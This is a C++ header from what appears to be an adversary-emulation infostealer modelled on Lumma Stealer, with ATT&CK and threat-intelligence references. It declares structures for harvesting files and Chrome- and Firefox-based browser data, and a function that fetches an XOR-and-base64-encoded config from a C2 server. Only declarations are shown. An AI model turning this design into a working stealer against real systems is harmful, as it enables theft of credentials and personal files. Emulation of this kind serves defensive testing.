/*
 * This file defines functionality for downloading and parsing the infostealer configuration
 */

#pragma once

#include "logger.hpp"
#include "comms.hpp"

#define FAIL_MALFORMED_CONFIG 0x54030
#define FAIL_WRONG_CONFIG_VER 0x54031
#define FAIL_BASE64_DECODE_ERROR 0x54032
#define FAIL_SEARCH_PATH_NOT_DIR 0x54033

#define MAX_JSON_KEY_LEN 32
#define MAX_SEARCH_TERMS 10
#define MAX_SEARCH_TERM_LEN 40
#define MAX_EXFIL_CONFIGS 100
#define CFG_XOR_KEY_LEN 4

#define EXFIL_TYPE_FILE 0
#define EXFIL_TYPE_BROWSER_CHROME_BASED 1
#define EXFIL_TYPE_BROWSER_FIREFOX_BASED 2

#define BASE_MAX_FILE_SIZE (20*1024*1024) // 20MB

#define EXFIL_CFG_PATH_BUF_NCHAR MAX_PATH + 5

struct exfil_config {
    DWORD type;
    wchar_t search_path[EXFIL_CFG_PATH_BUF_NCHAR];
    wchar_t search_terms[MAX_SEARCH_TERMS][MAX_SEARCH_TERM_LEN + 1];
    DWORD num_search_terms;
    wchar_t dest_path[MAX_PATH + 1];
    wchar_t dest_nt_path[EXFIL_CFG_PATH_BUF_NCHAR];
    DWORD depth;
    DWORD max_file_size;
    DWORD num_collected;
    bool created_staging_dir;
};

struct stealer_config {
    DWORD version;
    exfil_config exfil_cfgs[MAX_EXFIL_CONFIGS];
    DWORD num_exfil_cfgs;
};

inline bool _is_whitespace(char c) {
    return c == ' ' || c == '\n' || c == '\t' || c == '\r';
}

int _advance_whitespace(const char* cfg_blob, int start_index);

int _processIntVal(const char* cfg_blob, int start_index, PDWORD val_buf);

int _processStrVal(const char* cfg_blob, int start_index, wchar_t* val_buf, size_t max_char);

bool AddSearchTerm(exfil_config* p_exfil_cfg, const wchar_t* term);

/*
 * ParseConfig:
 *      About:
 *          Performs lazy JSON parsing of cfg_blog string into stealer_config struct.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD ParseConfig(const char* cfg_blob, stealer_config* cfg);

/*
 * FetchConfig:
 *      About:
 *          Downloads the stealer configuration from the C2 server.
 *          The configuration is XOR-encrypted and base64-encoded (the first
 *          4 bytes of the configuration are the XOR key)
 *      MITRE ATT&CK Techniques:
 *          T1027.013: Obfuscated Files or Information: Encrypted/Encoded File
 *          T1140: Deobfuscate/Decode Files or Information
 *          T1071.001: Application Layer Protocol: Web Protocols
 *      CTI:
 *          https://outpost24.com/blog/lummac2-anti-sandbox-technique-trigonometry-human-detection/
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD FetchConfig(comms_context* ctx, stealer_config* cfg);

void LogConfig(logger_ctx* ctx, stealer_config* cfg);